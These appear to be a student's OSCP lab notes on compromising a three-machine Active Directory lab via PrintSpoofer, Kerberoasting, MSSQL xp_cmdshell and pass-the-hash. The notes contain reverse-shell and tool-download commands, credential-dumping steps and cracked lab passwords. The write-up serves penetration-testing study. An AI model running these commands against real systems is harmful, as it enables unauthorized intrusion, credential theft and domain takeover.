## OSCP Lab B — Notes Summary

**Lab:** Active Directory chain across 3 machines using Kerberoasting, SQL Server abuse, and SeImpersonatePrivilege.
![[Screenshot 2026-05-02 at 11.57.35 PM.png]]
---

### Phase 1 — Initial Access (MS01: 192.168.162.147)

- Logged straight into MS01 via WinRM using the provided creds `Eric.Wallows / EricLikesRunning800`.
- No exploitation needed for the foothold.

---

### Phase 2 — Privilege Escalation (MS01)

- `whoami /priv` showed `SeImpersonatePrivilege` was enabled, and `spoolsv` was running.
- Uploaded `PrintSpoofer64.exe` and `nc64.exe` via evil-winrm's upload feature.
- Ran `PrintSpoofer64.exe -c "nc64.exe [kali] 9999 -e powershell"` → received reverse shell as `NT AUTHORITY\SYSTEM`.
- Added `Eric.Wallows` to local Administrators for persistence.

---

### Phase 3 — Credential Harvesting (MS01)

- Ran `nxc smb` with `lsassy` module → dumped `web_svc` and `MS01\Administrator` NTLM hashes.
- Ran `impacket-secretsdump` → got full local SAM including `Mary.Williams` and `support`.
- Cracked all hashes with `hashcat -m 1000` against rockyou:

|Hash|Account|Plaintext|
|---|---|---|
|`53e938166...`|web_svc|`Diamond1`|
|`d9358122...`|support|`Freedom1`|
|`3c4495bb...`|MS01\Administrator|`December31`|

---

### Phase 4 — Pivoting & Kerberoasting

- Set up `ligolo-ng` tunnel to reach `10.10.119.0/24` (internal AD network).
- Ran `impacket-GetUserSPNs` as `eric.wallows` → got TGS tickets for `sql_svc` and `web_svc`.
- Cracked with `hashcat -m 13100`:
    - `web_svc` → `Diamond1`
    - `sql_svc` → `Dolphin1`

---

### Phase 5 — Lateral Movement to MS02 (10.10.119.148)

- Connected to MSSQL on MS02 as `sql_svc:Dolphin1` using `impacket-mssqlclient`.
- Enabled `xp_cmdshell` via `sp_configure` → confirmed `SeImpersonatePrivilege` enabled.
- Set up a ligolo listener (`listener_add`) to proxy the reverse shell back through the tunnel.
- Downloaded `PrintSpoofer64.exe` and `nc64.exe` to MS02 via `xp_cmdshell + curl`.
- Ran PrintSpoofer through `xp_cmdshell` → SYSTEM reverse shell on MS02.

---

### Phase 6 — Domain Compromise (MS02 → DC01: 10.10.119.146)

- Ran `mimikatz sekurlsa::logonpasswords` on MS02 → extracted domain `OSCP\Administrator` NTLM hash: `59b280ba707d22e3ef0aa587fc29ffe5`.
- Passed the hash via `evil-winrm -H` to DC01 → domain admin shell.
- Read `proof.txt`: `3d02391b0b34ce1aea57965ad4babbe1`.

---

### Key Takeaways

- `SeImpersonatePrivilege` + running Spooler service = reliable PrintSpoofer path to SYSTEM. This technique appeared on both MS01 and MS02.
- MSSQL `xp_cmdshell` is a powerful lateral movement primitive — once you have SQL credentials, it's effectively an RCE channel.
- Kerberoasting works well against service accounts with weak passwords (`Dolphin1`). Always roast when you have domain user access.
- `lsassy` via `nxc` is faster than manually running mimikatz when you already have admin-level SMB access.